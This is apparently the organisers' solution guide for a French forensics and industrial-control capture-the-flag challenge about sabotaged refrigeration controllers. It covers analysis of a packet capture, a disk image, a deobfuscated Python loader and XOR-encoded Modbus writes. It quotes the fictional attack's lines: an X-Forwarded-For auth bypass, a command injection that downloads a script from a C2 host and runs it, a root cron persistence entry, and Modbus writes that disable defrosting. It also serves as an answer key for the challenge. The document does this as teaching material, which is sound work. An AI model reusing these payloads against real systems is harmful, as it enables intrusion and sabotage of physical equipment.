# Chambre Froide - solution (organisateurs)

Forensic / OT, on-demand (une instance par equipe, qui sert la capture et l'image disque de l'equipe). Flag : `pyr-ctf{<flag.txt>-<12hex par equipe>}`.

Inspiration : la campagne de sabotage de controleurs de refrigeration de supermarches de 2026 (France les 11-12 octobre, Europe le 2 novembre 2026), CERTFR-2026-ALE-012. Tout est fictif dans le challenge (editeur "Givrex", supervision "Givrex Boreal", magasin "Sup'Altitude", station "Peyrelance"). Ne jamais citer la campagne reelle dans un artefact visible par les joueurs.

## Lancer le challenge

```sh
docker build --build-arg FLAG="pyr-ctf{ch41n3_du_fr01d_r0mpu3-0123456789ab}" -t chambre-froide .
docker run --rm -p 8000:8000 chambre-froide
```

Puis http://localhost:8000. La page d'accueil propose la capture et l'image disque (générées pendant le build, à partir du flag).

## Ce que le joueur a

- Une instance (`http`, port 8000). Sa page d'accueil (`/`) propose deux telechargements : `/files/chambre-froide.pcapng`, la capture du port miroir (environ 470 Ko), et `/files/superviseur.img.gz`, image ext4 (64 Mo, environ 70 Ko compresses) du disque du superviseur `sv-peyrelance`.
- Le joueur ouvre la capture dans son propre Wireshark.

## Chaine de solve

1. **Wireshark, filtre `http.request.method == "POST"`** : deux POST de `203.0.113.66` vers `10.20.0.10`, `/cgi-bin/diag.cgi`. Follow TCP stream (ou le noeud `HTML Form URL Encoded`) donne le corps ; filtre `ip.addr == 203.0.113.66` pour toute la sequence :
   - stream precedent : `GET /cgi-bin/admin.cgi?page=diag` avec `X-Forwarded-For: 127.0.0.1`, repondu 200 avec un cookie `GBSESS` : contournement d'authentification (la page est reservee au localhost, l'en-tete est cru).
   - 1er POST : `action=ping&host=10.20.0.20;curl -sk https://198.51.100.23/u -o /var/lib/givrex/.cache/sync.py;python3 /var/lib/givrex/.cache/sync.py` (URL-encode) : injection de commande dans le champ `host`.
   - 2e POST : `echo '4,19,34,49 * * * * root python3 .../sync.py' > /etc/cron.d/givrex-sync` : persistance.
2. **Disque** : `gunzip superviseur.img.gz`, puis Sleuth Kit :
   - `fls -r superviseur.img` : repere `/var/lib/givrex/.cache/sync.py` (inode 42), `.done`, `/etc/cron.d/givrex-sync` (15), `/var/log/lighttpd/access.log` (45), `/home/maint/.bash_history` (27).
   - `icat superviseur.img 42 > sync.py` (ou `debugfs -R "cat /var/lib/givrex/.cache/sync.py" superviseur.img`). Idem `icat ... 15` et `45`.
   - `fls -r -m / superviseur.img > body.txt; mactime -b body.txt -z UTC -d` : `sync.py` cree a 22:58:21Z, `.done` a 22:59:05Z, `givrex-sync` a 22:59:31Z, juste apres les deux POST du pcap (22:58:20 et 22:59:30). L'`access.log` est en `+0200` (00:58:20 le 12/10) : meme evenement, deux fuseaux, a ne pas confondre.
3. **De-obfuscation** : `sync.py` ne contient qu'une ligne `import zlib,base64;exec(zlib.decompress(base64.b64decode("...")))`. `base64 -d | zlib` (CyberChef : From Base64 + Zlib Inflate, ou `python3 -c` en remplacant `exec` par `print`) donne le vrai script :
   - `KEY = b"FRIMAS"`, `ORDER = [4, 1, 6, 2, 5, 3]` ;
   - 96 octets de charge utile (recuperee du C2 `198.51.100.23`, TLS opaque dans le pcap, donc illisible), decoupes en six morceaux de 16 octets, chaque morceau XOR `KEY` (cle repetee, **qui repart de zero a chaque morceau**), le morceau `i` ecrit sur l'unite `ORDER[i]` par FC16 sur `0x0200..0x0207`, puis FC6 `0x0101 = 400` et `0x0102 = 1` (blocage du degivrage).
4. **Pcap** : filtre `modbus.func_code == 16` : six requetes `Query` et six `Response` (les `Response` renvoient seulement l'adresse et le nombre de mots, sans donnees ; il faut cliquer une `Query`), vers `10.20.0.20:502`, unites 4, 1, 6, 2, 5, 3 dans cet ordre chronologique (22:58:40Z, toutes les 4 s). Pour chaque requete, les 16 derniers octets du paquet (noeud `Modbus`, ou le volet hexa dont les octets du Modbus sont surlignes) sont les mots ecrits.
5. **CyberChef** : pour chaque unite, `From Hex` puis `XOR` (key `FRIMAS`, type UTF8, schema Standard, sans "null preserving"), un morceau a la fois. Concatener dans l'ordre `ORDER` (unites 4, 1, 6, 2, 5, 3 = morceaux 1 a 6). Le flag s'arrete au `}` ; le reste du dernier morceau est du bruit pseudo-aleatoire. Note : `sync.py` complete la charge utile avec des `\x00` jusqu'a 96 octets, alors que le C2 a en fait envoye 96 octets avec un bourrage pseudo-aleatoire apres le `}` (le flag se termine au premier `}`). Ce decalage de fiction est sans effet sur le solve.

Pieges voulus : XOR du blob complet d'un coup (la cle se decale a chaque morceau, les 16 octets ne sont pas multiples des 6 de la cle), ordre chronologique (4, 1, 6, 2, 5, 3) different de l'ordre des unites (1 a 6), les unites 1..6 portent des etiquettes ASCII legitimes ("LAITAGES"...) que l'ecriture remplace.

### Variante : texte clair connu

Sans lire le disque pour la cle, on devine que le flag commence par `pyr-ctf{` : si le joueur suppose quel morceau est le premier (l'unite 4, premiere ecrite, ou en essayant les six), `chunk XOR b"pyr-ctf{"` donne `FRIMAS` repete (`FRIMASFR`). Le disque reste necessaire pour `ORDER` (sans lui, il faut deviner les permutations ou s'appuyer sur les fragments lisibles `gl4c3_...`).

`solve.py <pcap> <sync.py>` fait le calcul complet.

## Pistes fausses

- `/home/maint/.bash_history` et `boreal.conf` : bruit d'exploitation normal.
- Les FC3 (lecture 0x0000 toutes les 30 s) et le FC6 legitime de 21:47Z sur l'unite 3 ne portent aucun flag.
- Les echanges `10.20.0.10 -> 198.51.100.23:443` ne contiennent rien d'exploitable.
